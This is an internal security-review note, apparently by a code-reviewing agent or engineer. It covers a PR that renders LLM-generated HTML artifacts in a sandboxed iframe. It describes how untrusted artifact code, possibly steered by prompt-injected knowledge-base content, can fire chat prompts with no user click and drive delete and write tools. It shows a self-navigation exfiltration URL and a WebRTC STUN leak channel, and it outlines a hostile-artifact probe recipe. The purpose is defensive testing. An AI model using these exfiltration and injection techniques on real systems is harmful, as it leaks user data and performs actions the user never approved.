---
title: JengoKnowledge 5825 (GENUI-06 sandboxed HTML artifacts) review - the iframe sandbox holds, but the bridge reuses a click-driven action flow for untrusted code
source: task 5825 (JengoWork board 75), PR <github-org>/jengo-knowledge #73, commit 3bdc84d, 2026-10-19
type: discovery
date_integrated: 2026-10-19
tags: [jengoknowledge, genui, iframe-sandbox, csp, postmessage, prompt-injection, review, stacked-pr, playwright]
relevance_to_jengo: any feature that renders LLM-generated code and lets it call back into an existing UI action flow; any stacked PR whose predecessors got reviewer fixes before a squash merge
---

# Verdict: CHANGES REQUESTED, review_confidence 45

The security-critical boundary is correct and I re-verified it in real Chromium against the PR's own
`buildArtifactSrcDoc`: `sandbox="allow-scripts"` without `allow-same-origin` gives origin `null`;
`localStorage`, `document.cookie`, `parent.document`, `top.location`, `fetch` and `new Image()` are all
blocked and nothing reached a local listener. What failed review is what sits **behind** the bridge.

# Findings

1. **A click-driven action flow was handed to untrusted code.** GENUI-02's `send_prompt` is safe for registry
   widgets because a trusted button needs a user click. The artifact bridge forwards a `postMessage`
   `send_prompt` into the same `onAction` -> `sendText` path with no gesture and no limit; the only guard is
   `streaming`. A probe artifact that never got a click delivered 30 validated messages in 3 s. The chat loop
   exposes all `KnowledgeToolService` tools (delete_document, delete_entity, write_document, import_website)
   and only checks the viewer's member scope, so untrusted code can drive writes as the user. Fix = a
   parent-owned confirm bar (one pending slot per artifact), not a rate limit.
   **Review question to ask:** when untrusted code is wired into an existing action channel, what did that
   channel assume about its caller (a click, a trusted renderer), and what can the downstream consumer do?
2. **CSP `default-src 'none'` + sandbox is not "no network".** Measured: `location.href =
   'http://host/leak?d=...'` from inside the sandbox reached a listener (self-navigation is not governed by
   CSP or sandbox), and an `RTCPeerConnection` with a `stun:` server sent 2 UDP datagrams. `fetch`/XHR/img/font
   are blocked. The data at risk is only what the LLM embedded in the artifact, but with prompt-injected KB
   content that is still a channel. Write the security paragraph (and the model's contract text) honestly.
3. **Autosize via `documentElement.scrollHeight` runs away** on `min-height:100vh` + body margin: 68 resize
   messages, +16 px each, up to the clamp. Tell the model to use fixed px heights.
4. **The bridge object is defined after the artifact markup**, so a script calling `genui.sendPrompt` at parse
   time throws `ReferenceError` (first probe run delivered 0 messages for exactly this reason). Define the
   object before the artifact, keep the resize reporter after.
5. **Fullscreen returns a different React tree**, so the iframe remounts (state lost, on-load code re-runs).
6. The "Playwright proof 8/8" in the PR body was not in the diff. Acceptance evidence that is not committed
   cannot be re-run.

# Stacked-PR trap (process)

PR #73 sat on `feat/5826-genui-showcase`. #70/#71/#72 were squash-merged to develop AFTER reviewer fixes, but
the #73 branch still carried the pre-fix predecessor commits. GitHub showed **1595 additions / 17 files**;
the task's own commit is **360 additions / 9 files**. Merging develop into the branch conflicted in 6 files.
`git cherry-pick <task commit>` onto `origin/develop` applied cleanly. Do not review the PR-level diff of a
stacked branch whose base already merged: cherry-pick the task commit and review that.

# Probe recipe (reusable, about 100 lines, needs no running app)

1. `npx tsc src/lib/genuiArtifact.ts --outDir .test-build --module es2022 --target es2022 --skipLibCheck --ignoreConfig`
   and a small node script that calls the real `buildArtifactSrcDoc` on hostile artifacts, writing JSON.
2. Python Playwright page that mounts `<iframe sandbox="allow-scripts" srcdoc=...>` and copies the
   component's `onMessage` handler 1:1; local `HTTPServer` (records any request) and a UDP socket (records
   datagrams) as egress detectors; the parent seeds `localStorage['jk_session']` and a cookie as canaries.
3. Hostile artifacts: boundary probe (reports through a custom probe message), `genui.sendPrompt` storm on
   `load`, self-navigation + `RTCPeerConnection` exfil, `min-height:100vh` autosize.
Caveat: the parent page is a replica, so the claim about the app's own handler comes from reading
`ProjectPage.tsx`, not from running it.

# Host condition (again)

C: was at 100% (about 150 MB free): `npm ci` -> ENOSPC, `dotnet test` impossible. What worked: junction
`frontend/node_modules` from a sibling review worktree with the same `package-lock.json`
(`New-Item -ItemType Junction` in PowerShell; `cmd //c mklink` under Git Bash strips the backslashes and makes
a dead link), `tsc -p tsconfig.app.json --noEmit` (needs no output space), and compiling `GenUiValidator.cs`
alone in a throwaway console project (about 10 MB) to run the validator tests. `dotnet test` has no
`--no-incremental` switch (MSB1001). See jengoknowledge-5822-genui-data-widgets-review-three-fixes-react-query-placeholder-and-host-out-of-disk-memory.md
and the disk audit (task 5187).

Next: the implementer applies the confirm gate, recreates the PR from develop and commits the sandbox proof;
the review then repeats on the new head (re-run the probe, add the no-click check).
